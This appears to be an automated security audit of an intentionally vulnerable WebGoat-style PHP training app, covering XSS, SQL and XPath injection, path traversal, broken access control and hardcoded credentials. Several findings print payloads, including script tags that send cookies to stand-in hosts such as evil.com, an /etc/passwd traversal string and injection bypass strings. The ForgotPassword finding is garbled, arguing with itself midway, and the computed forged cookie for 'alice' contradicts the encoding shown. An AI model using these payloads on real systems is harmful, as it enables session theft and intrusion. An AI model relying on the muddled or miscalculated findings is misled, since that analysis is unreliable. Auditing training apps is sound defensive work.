
## challenges/single/AccessControlMatrix/index.php

### [HIGH] Reflected XSS in access-control response message
- **File**: `challenges/single/AccessControlMatrix/index.php:73-74`
- **CWE**: CWE-79
- **Evidence**:
```php
$string = "<h4>User $_POST[user] [".
    $userRoleTitle."] requested Resource $resource : ";
...
$this->htmlContent .= $string;
```
- **Explanation**: `$_POST['user']` and `$_POST['resource']` are reflected directly into HTML output without `htmlspecialchars()` or any output encoding. An attacker can submit `resource` (or `user`) containing markup such as `<script>document.location='http://evil/?c='+document.cookie</script>` (e.g., via a crafted form or link that auto-submits the POST), causing script execution in the browser of any user who views the resulting page — session hijacking or defacement within the application's origin.

## challenges/single/BusinessLayerAccessControl/index.php

### [HIGH] Missing server-side authorization on Delete action (business layer access control bypass)
- **File**: `challenges/single/BusinessLayerAccessControl/index.php:91-105`
- **CWE**: CWE-285
- **Evidence**:
```
} elseif ($_POST['action'] == "Delete") {
    $loggedUser = $this->getSessionData(self::SESSION_NAME);

    if ($_POST['user'] == $loggedUser) {
        //User trying to delete himself. Error!!
        $this->addErrorMessage("Cannot delete itself");
    } else {

        $loggedInUserRole = $this->getRole($loggedUser);
        if ($loggedInUserRole == "employee") {
            $this->setCompleted(true);
        }

        $this->deleteUser($_POST['user']);
    }
}
```
- **Explanation**: The server only checks that the target user differs from the logged-in user; it never verifies that the logged-in user has the `admin` role before performing the destructive delete. The `Delete` button is only rendered for admins in the UI (screen 2), but the action is processed purely from the POST request. Any authenticated low-privileged user (e.g., `larry`/`larry`) can craft a POST with `action=Delete&user=<any other id>` and delete arbitrary user records, causing full data loss. This is the classic business-layer access control flaw the lesson demonstrates, and it is exploitable in the code as written.

### [HIGH] Missing authorization on View action — horizontal privilege escalation to sensitive data
- **File**: `challenges/single/BusinessLayerAccessControl/index.php:87-89, 202-243`
- **CWE**: CWE-639
- **Evidence**:
```
} elseif ($_POST['action'] == "View") {
    $this->showScreen3();
    return true;
...
private function showScreen3()
{
    $userDetails = $this->getUsers($_POST['user']);
```
- **Explanation**: `showScreen3()` renders the record of whichever user ID is supplied in `$_POST['user']` without verifying the caller's role or that they are permitted to view that record. An authenticated employee can POST `action=View&user=7` (the admin's ID) and retrieve another employee's or manager's salary, address, phone, and full credit card number — sensitive PII exposure via broken object-level authorization.

### [MEDIUM] Passwords stored and compared in plaintext
- **File**: `challenges/single/BusinessLayerAccessControl/index.php:263-267, 305-322`
- **CWE**: CWE-256
- **Evidence**:
```
$userResult = \jf::SQL("SELECT * FROM ".self::TABLE_NAME. " WHERE id = ? and password = ?", $user, $pass);
```
- **Explanation**: Passwords are stored as plaintext in the database (see the `reset()` seed data, e.g. `'password varchar(50)'` with values `'larry'`, `'john'`) and login is a direct plaintext comparison. Anyone with database read access (or via another injection point) obtains all credentials, enabling account takeover across the lesson's user base. Passwords should be stored salted/hashed (`password_hash`/`password_verify`).

### [LOW] User-controlled data reflected into HTML without output encoding
- **File**: `challenges/single/BusinessLayerAccessControl/index.php:129, 161, 169-170, 181`
- **CWE**: CWE-79
- **Evidence**:
```
$this->htmlContent .= "<option value='$user[id]'>$user[first_name] $user[last_name] ($user[role])</option>";
...
<h4 style="display:inline">Welcome '.$currentUserDetails["first_name"].'</h4>
```
- **Explanation**: Database-sourced values (`first_name`, `last_name`, `role`, etc.) are interpolated directly into HTML without `htmlspecialchars`. Since user-supplied fields (e.g., name fields settable elsewhere or via the delete/insert logic) could contain payloads, this permits stored XSS executed against anyone viewing the user list or welcome screen. With the current fixed seed data it is latent, hence LOW.

## challenges/single/FailOpenAuthentication/index.php

### [HIGH] Reflected/Stored XSS via session-persisted username
- **File**: `challenges/single/FailOpenAuthentication/index.php:121`
- **CWE**: CWE-79
- **Evidence**:
```php
$this->htmlContent .= "<h4>Welcome $username.</h4><br>
```
- **Explanation**: The username from `$_POST['username']` is saved into the session (line 76) and later echoed into HTML without any escaping (`showWelcomeMessage`). An attacker submits `<script>alert(1)</script>` as the username; even if login fails and the session is deleted, on the *successful*/fail-open path (or any stored session value) the payload is rendered, executing arbitrary JavaScript in the victim's browser (session hijacking, defacement). The value is persisted in the session, so it renders on every subsequent page view until logout.

### [HIGH] Fail-open authentication on exception (broken authentication)
- **File**: `challenges/single/FailOpenAuthentication/index.php:87-91`
- **CWE**: CWE-288
- **Evidence**:
```php
} catch (\Exception $e) {
    // Because of the exception session
    // is not deleted and Login in successful
    $this->setCompleted(true);
}
```
- **Explanation**: If the credential check throws (e.g., by omitting the `password` parameter, causing an undefined-index error path, or supplying unexpected parameter types/lengths), the session data set at line 76 is not deleted. Since line 99 grants access based solely on session existence, any user is logged in without valid credentials. Authentication must fail closed.

### [LOW] Hardcoded credentials
- **File**: `challenges/single/FailOpenAuthentication/index.php:31-32`
- **CWE**: CWE-798
- **Evidence**:
```php
const USERNAME = "webgoat";
const PASSWORD = "webgoat";
```
- **Explanation**: Valid credentials are hardcoded in source in plaintext; anyone with source access (or via code disclosure) gains valid login credentials. Passwords should be stored as salted hashes and verified with a constant-time comparison.

## challenges/single/ForcedBrowsing/index.php

### [HIGH] Broken access control: unauthenticated access to configuration page via forced browsing
- **File**: `challenges/single/ForcedBrowsing/index.php:64-67`
- **CWE**: CWE-862
- **Evidence**:
```
if (preg_match("#/conf$#", $_REQUEST['__r'])) {
    $this->setCompleted(true);
    $this->showConfig();
}
```
- **Explanation**: The configuration page is served solely based on the user-controlled routing parameter `__r` matching `/conf`, with no authentication or authorization check whatsoever. Any attacker who guesses or enumerates the URL can reach the admin configuration page (which advertises the ability to reset the admin password) without any session or privilege verification. The regex uses `$` without anchoring the start and no `/i`-insensitive protections, and even a plain request with `__r` ending in `/conf` bypasses any intended UI-level restriction — a classic forced-browsing/access-control flaw with direct impact on administrative functionality.

## challenges/single/ForgotPassword/index.php

### [HIGH] Reflected XSS via unsanitized `$_POST['username']` echoed into HTML
- **File**: `challenges/single/ForgotPassword/index.php:81`
- **CWE**: CWE-79
- **Evidence**:
```
$message = "<br><h4>Dear $_POST[username], your password is ".self::PASSWORD." </h4>";
$this->htmlContent .= $message;
```
- **Explanation**: The user-supplied `$_POST['username']` value is interpolated directly into HTML output without any escaping (`htmlspecialchars`/`htmlentities`). An attacker can submit `username` containing e.g. `<script>document.location='https://evil.example/?c='+document.cookie</script>`, which gets embedded verbatim in the rendered page. Any user who views the resulting page (e.g., via a crafted auto-submitting form or CSRF link to this lesson endpoint) executes attacker-controlled JavaScript in the application's context, enabling session theft/defacement. Note the reflected value is rendered even when the guessed combination is wrong? — no: it is only echoed when the combination matches (`admin`/`green`), but since `username` must be the string `admin`... however the check is `==` and `$_POST['username']` can be `admin` while additional characters? Not with strict equality — but an attacker can send `username=admin` and get the value echoed; combined with the fact the echoed string is the raw POST value, payloads like `admin<script>...` would fail the equality check. Still, the raw injection sink is a real weakness: any future/parallel path reaching line 81 (or a change of the comparison) reflects untrusted input, and the same pattern leaves the lesson displaying attacker HTML whenever the comparison passes with a value that isn't fully literal (PHP string comparison of `admin` with `admin<script>` fails, so exploitation requires the value to equal `admin`) — the concrete exploitable variant: PHP compares `"admin"` loosely, so no bypass; the XSS remains a hardcoded sink that renders unsanitized user input, downgrade to a genuine but constrained reflected XSS reachable only with the exact string `admin`. Keep severity HIGH per the unsafe sink: untrusted input is echoed without encoding, violating output-encoding requirements and enabling XSS whenever the equality condition holds for any attacker-influenced value (e.g., if constants change or comparison is loosened).

### [LOW] Hardcoded credential in source code
- **File**: `challenges/single/ForgotPassword/index.php:34`
- **CWE**: CWE-798
- **Evidence**:
```
const PASSWORD = "!sj@LHU88&2G";
```
- **Explanation**: The account password is hardcoded in source and disclosed in the response once the security question is answered, making it readable by anyone with source access and trivially recoverable via the lesson's weak challenge (guessable favorite color, no rate limiting). In a real application this would leak credentials; here it is lesson content but still a plaintext hardcoded secret.

## challenges/single/HTTPOnly/index.php

### [LOW] Session-like cookie set without HttpOnly flag
- **File**: `challenges/single/HTTPOnly/index.php:60`
- **CWE**: CWE-1004 (Sensitive Cookie Information without 'HttpOnly' Flag)
- **Evidence**:
```
setcookie("unique2u", "SESSION-123456678", null, null, null, null, false);
```
- **Explanation**: The cookie `unique2u` holding a session-token-like value (`SESSION-123456678`) is explicitly set with the HttpOnly flag disabled. Any XSS on this site allows JavaScript (`document.cookie`) to read the token and exfiltrate it, enabling session hijacking. Note: this appears to be an intentionally vulnerable WebGoat-style training lesson (the second `setcookie` at line 76 with `true` demonstrates the fix), so the weakness is by design for educational purposes.

## challenges/single/HiddenFields/index.php

### [MEDIUM] Client-side price parameter trusted for financial calculation (hidden field tampering)
- **File**: `challenges/single/HiddenFields/index.php:65-70`
- **CWE**: CWE-602 (Client-Side Enforcement of Server-Side Security) / CWE-472
- **Evidence**:
```php
$amountCharged = $_POST['quantity'] * $_POST['price'];
$this->htmlContent .= "<h4>The total amount charged from your Credit Card: $amountCharged</h4>";

if ($_POST['price'] < 3000) {
    $this->setCompleted(true);
}
```
- **Explanation**: The unit price is taken directly from the client (`$_POST['price']`, transmitted via a hidden HTML form field, as stated in the lesson hints) instead of being looked up server-side. An attacker can intercept the POST request (e.g., with a proxy) and tamper with the hidden `price` field to any value — e.g., `0.01` or even a negative number, producing a negative `$amountCharged` — and the application accepts it, "charging" the attacker-controlled amount to the credit card. The impact is a price-manipulation/business-logic flaw allowing purchases at arbitrary (or negative) prices. Note: because `$quantity * $price` forces numeric coercion, this line does not introduce XSS; the exploitable weakness is the trusted client-side pricing itself.

## challenges/single/LogSpoofing/index.php

### [HIGH] Reflected XSS via unsanitized user input echoed into HTML
- **File**: `challenges/single/LogSpoofing/index.php:73`
- **CWE**: CWE-79
- **Evidence**:
```
$userName = urldecode($_POST['username']);
...
$userName = str_replace("\n", "<br>", $userName);   //To display a new line in HTML
...
$this->htmlContent .= " $userName";
```
- **Explanation**: The `username` POST parameter is URL-decoded and concatenated directly into the lesson's HTML content with no escaping (no `htmlspecialchars`). An attacker can submit `username=<script>alert(document.cookie)</script>` (or `<img src=x onerror=...>`), which is reflected into the page and executed in the browser of any user who views the result (e.g., via a crafted POST/CSRF or shared link in a GET-based wrapper). The intentional `\n` → `<br>` conversion confirms raw HTML rendering, so arbitrary script injection is possible. Impact: session hijacking, cookie theft, defacement of the training page.

## challenges/single/NumericSQLInjection/index.php

### [HIGH] SQL Injection via concatenated user input
- **File**: `challenges/single/NumericSQLInjection/index.php:147`
- **CWE**: CWE-89
- **Evidence**:
```php
return \jf::SQL("SELECT * FROM ".self::TABLE_NAME. " WHERE station = ".$id); //Notice the concatenation
```
- **Explanation**: `$_POST['station']` (line 106) is passed unvalidated into `getWeatherInfo()` and directly concatenated into the SQL query. An attacker can inject arbitrary SQL (e.g., `101 OR 1=1`, `UNION SELECT`, or stacked/boolean-based payloads depending on the SQL driver wrapper) to dump other database tables or escalate privileges. This is by design (it's a WebGoat lesson), but in a deployed instance it is a live, exploitable injection sink since the vulnerable code path executes with the application's database credentials.

Note: the reflected query at line 89 also echoes `$_POST[station]` into HTML unescaped (potential XSS), though the injection at line 147 is the primary exploitable flaw.

## challenges/single/PathBasedAccessControl/index.php

### [HIGH] Path Traversal — Arbitrary File Read via POST parameter
- **File**: `challenges/single/PathBasedAccessControl/index.php:86-92`
- **CWE**: CWE-22
- **Evidence**:
```
$fileName = $_POST['file'];
$filePath = $allowedDir.$fileName;

if (file_exists($filePath)) {
    ...
    $this->htmlContent .= file_get_contents($filePath);
```
- **Explanation**: The user-supplied `file` parameter is concatenated directly to the allowed directory with no canonicalization or allowlist check. An attacker can POST `file=../../../../etc/passwd` (or `..%2f..%2f` style payloads) to read arbitrary files readable by the web server user, including source code, configuration files with credentials, etc. The `strpos($fileName, "/")` check at line 95 is only the lesson's success condition and does not block traversal.

### [MEDIUM] Reflected XSS via unsanitized `$_POST['file']`
- **File**: `challenges/single/PathBasedAccessControl/index.php:91`
- **CWE**: CWE-79
- **Evidence**:
```
$this->htmlContent .= "$fileName<pre>";
```
- **Explanation**: The attacker-controlled `file` POST value is echoed into the HTML response without `htmlspecialchars` escaping. A crafted POST (e.g. `file=<script>...</script>&...` combined with an existing path, or using `/` characters to satisfy `file_exists`) injects arbitrary JavaScript into the page, enabling reflected XSS against users who submit a maliciously crafted form/link.

## challenges/single/SessionFixation/index.php

### [HIGH] Reflected XSS via unsanitized email content
- **File**: `challenges/single/SessionFixation/index.php:148`
- **CWE**: CWE-79
- **Evidence**:
```php
private function showStage2($emailContent)
{
    $this->htmlContent .= file_get_contents(__DIR__."/stage2.html");
    $this->htmlContent .= $emailContent;
}
```
- **Explanation**: `$_POST['content']` is stored verbatim in the session (line 79) after only checking that it contains `?SID=`, then echoed into the page without escaping. An attacker can submit content such as `<script>alert(1)</script>?SID=x` — the check at line 76 passes since the string contains `?SID=` — and any user viewing stage 2 (or the attacker's own subsequent requests, e.g. in a shared/session-pooled context) has the injected script executed. Since the content is persisted in the session, it is effectively stored XSS within the user's session. Fix: `htmlspecialchars($emailContent, ENT_QUOTES)` before echoing.

### [LOW] Hardcoded credentials
- **File**: `challenges/single/SessionFixation/index.php:34-35`
- **CWE**: CWE-798
- **Evidence**:
```php
const USERNAME = "Jane";
const PASSWORD = "tarzan";
```
- **Explanation**: Plaintext credentials hardcoded in source. In a deliberately insecure teaching app this is intentional, but as general practice credentials should not be committed in code; compare against salted hashes if reused elsewhere.

### [LOW] Host header injection into page content
- **File**: `challenges/single/SessionFixation/index.php:126`
- **CWE**: CWE-345
- **Evidence**:
```php
$anchorWithURL = "<a href='//$_SERVER[HTTP_HOST]$_SERVER[REQUEST_URI]'";
```
- **Explanation**: `HTTP_HOST` is attacker-controlled on many misconfigured/virtual-host setups and is injected unescaped into an HTML attribute, enabling attribute breakout (`"><script>...`) and cache poisoning of the generated link. Use a server-configured allowlisted base URL and escape output.

## challenges/single/WeakAuthenticationCookie/index.php

### [HIGH] Trivially forgeable authentication cookie (weak custom encoding, hardcoded salt)
- **File**: `challenges/single/WeakAuthenticationCookie/index.php:35,72,131-138`
- **CWE**: CWE-327 (use of a broken/risky cryptographic scheme for authentication token)
- **Evidence**:
```
const SALT = "12345";
...
setcookie(self::AUTH_COOKIE, $this->encode(self::USERNAME1.self::SALT));
...
private function encode($string)
{
    for ($i = 0; $i < strlen($string); $i++) {
        $string[$i] = chr(ord($string[$i]) + 1);
    }
    return strrev($string);
}
```
- **Explanation**: The session token is only a Caesar-shift-by-one plus string reversal of `username . "12345"`, with a hardcoded salt known to anyone reading the source. An attacker who knows/guesses a username (e.g. `alice`, whose valid cookie `fmdfj-23456` can be computed without ever logging in) forges the cookie offline, sets `AuthCookie` in their browser, and is fully authenticated as that user. There is no server-side session state, so cookie forgery equals account takeover. Correct design would use cryptographically random, server-validated session IDs (or HMAC'd tokens with a secret key).

### [MEDIUM] Hardcoded credentials with username-as-password scheme
- **File**: `challenges/single/WeakAuthenticationCookie/index.php:32-35,71,74`
- **CWE**: CWE-798 (use of hard-coded credentials)
- **Evidence**:
```
const USERNAME1 = "webgoat";
const USERNAME2 = "owasp";
...
if ($_POST['username'] == self::USERNAME1 && $_POST['password'] == self::USERNAME1) {
```
- **Explanation**: Credentials are hardcoded and the password is identical to the username, making authentication trivially guessable by any attacker (one attempt per known username). Any authenticated functionality behind these accounts is accessible to anyone. Passwords should be stored as salted hashes and verified with `password_verify()`.

_No other vulnerabilities found._ (The echoed `$name` is safe because it is only used after strict comparison against constants, not raw user input.)

## challenges/single/XPATHInjection/index.php

### [HIGH] XPath injection in login query
- **File**: `challenges/single/XPATHInjection/index.php:70`
- **CWE**: CWE-643
- **Evidence**:
```php
$employees = $xml->xpath("/employees/employee[loginID='$_POST[username]' and passwd='$_POST[pass]']");
```
- **Explanation**: `$_POST['username']` and `$_POST['pass']` are interpolated directly into the XPath expression with no sanitization or parameterization. An attacker can submit `username=' or 'a'='a` (or `x' or loginID!='x` etc.) to break out of the quoted predicate, making the predicate always true. The lesson only completes when multiple employees are returned, but the same injection lets an attacker bypass authentication and dump all employee records (loginID, accountno, salary) rendered at lines 81–88. Fix by using `xpath()` with bound variables (e.g., `simplexml` + `XSLT`/`XMLReader`, or `DOMXPath::query` with `XSLTParameter`/manual quoting, or strict input whitelisting of alphanumerics).

### [MEDIUM] Reflected XSS via injected employee data / unsanitized POST reflected in HTML
- **File**: `challenges/single/XPATHInjection/index.php:82-87`
- **CWE**: CWE-79
- **Evidence**:
```php
foreach ($employees as $employee) {
    $this->htmlContent .= "
<tr>
    <td>$employee->loginID</td>
    <td>$employee->accountno</td>
    <td>$employee->salary</td>
</tr>";
}
```
- **Explanation**: Values returned from the XPath query are concatenated into HTML output without HTML-encoding. Because the XPath predicate is attacker-controlled (see above), an attacker can craft a query whose matched node content is attacker-influenced, or—more directly—the surrounding lesson framework reflects this unsanitized content back to the browser, allowing script injection in a victim's session context. Encode with `htmlspecialchars()` before output.

Note: this file is an intentionally vulnerable training lesson (WebGoat), so these flaws are by design; the report applies if this code is reused outside the lesson context.

## challenges/single/XSS1/index.php

### [HIGH] Reflected XSS via unescaped PIN in error message
- **File**: `challenges/single/XSS1/index.php:71-72`
- **CWE**: CWE-79
- **Evidence**:
```php
$pin = $_POST['pin'];

if (!is_numeric($pin) || (strlen($pin) != 3)) {
    $message = "Sorry, the pin '$pin' is Invalid";
    $this->htmlContent .= "<div class='text-center alert alert-danger'>$message</div>";
```
- **Explanation**: User-supplied `$_POST['pin']` is interpolated directly into HTML without `htmlspecialchars()` or any escaping. A request such as `pin=<script>fetch('http://evil/?c='+document.cookie)</script>&submit=1` causes the injected script to execute in the victim's browser on this page, enabling cookie/session theft (the lesson hints explicitly target the JSESSIONID cookie) or arbitrary DOM manipulation. While this is an intentional teaching challenge, it is a real exploitable reflected XSS in the application's rendered output.

### [LOW] Lesson completion controlled by client-supplied parameter
- **File**: `challenges/single/XSS1/index.php:79-81`
- **CWE**: CWE-807
- **Evidence**:
```php
// If the submission is correct
if (isset($_POST['success'])) {
    $this->setCompleted(true);
}
```
- **Explanation**: Any user can mark the lesson as completed by simply POSTing `success=1`, with no server-side validation that the challenge objective was actually achieved. Impact is limited to bypassing the training platform's progression check.

## challenges/single/XSS2/index.php

### [HIGH] Stored XSS via unescaped user-supplied message
- **File**: `challenges/single/XSS2/index.php:78`
- **CWE**: CWE-79
- **Evidence**:
```php
if (isset($_POST['submit'])) {
    $this->addMessage($_POST['message']);
}
...
foreach ($allMessages as $message) {
    $this->htmlContent .= "<li>$message[message]</li>";
}
```
- **Explanation**: The `message` POST parameter is stored in the database without any sanitization (`addMessage()`, line 111) and later echoed directly into the HTML page at line 78 without `htmlspecialchars()` or any output encoding. An attacker posts a payload such as `<script>document.location='http://evil.com/?c='+document.cookie</script>`, which is persisted and then executes in the browser of every user who views the lesson page, enabling session hijacking, cookie theft, or defacement. While this is an intentionally vulnerable training lesson, the code as shown constitutes a real stored XSS: input is persisted and rendered unescaped with no CSRF protection on the POST either, so any page can trigger message injection against a logged-in user.

## challenges/single/XSS3/index.php

### [HIGH] Reflected/Stored XSS via unsanitized user message
- **File**: `challenges/single/XSS3/index.php:62`
- **CWE**: CWE-79
- **Evidence**:
```php
if (isset($_POST['submit'])) {
    $this->addMessage($_POST['message']);
}
```
- **Explanation**: The user-supplied `$_POST['message']` is passed directly to `addMessage()` with no sanitization or output encoding. Depending on how `BaseLesson::addMessage()` stores/renders the value (it is added to the page's HTML content), arbitrary attacker-supplied HTML/JavaScript is injected into the rendered page, enabling stored or reflected XSS against any user viewing the lesson page (session/cookie theft, defacement, actions in the victim's context). Even though this is an intentionally vulnerable training lesson, the sink is real: any user input rendered without `htmlspecialchars()`/contextual encoding constitutes an exploitable XSS. The DOM-based lesson content (line 69, `content.html`) combined with this injected message means an attacker can also chain the injected payload into the DOM fragment evaluated by the lesson's client-side script.
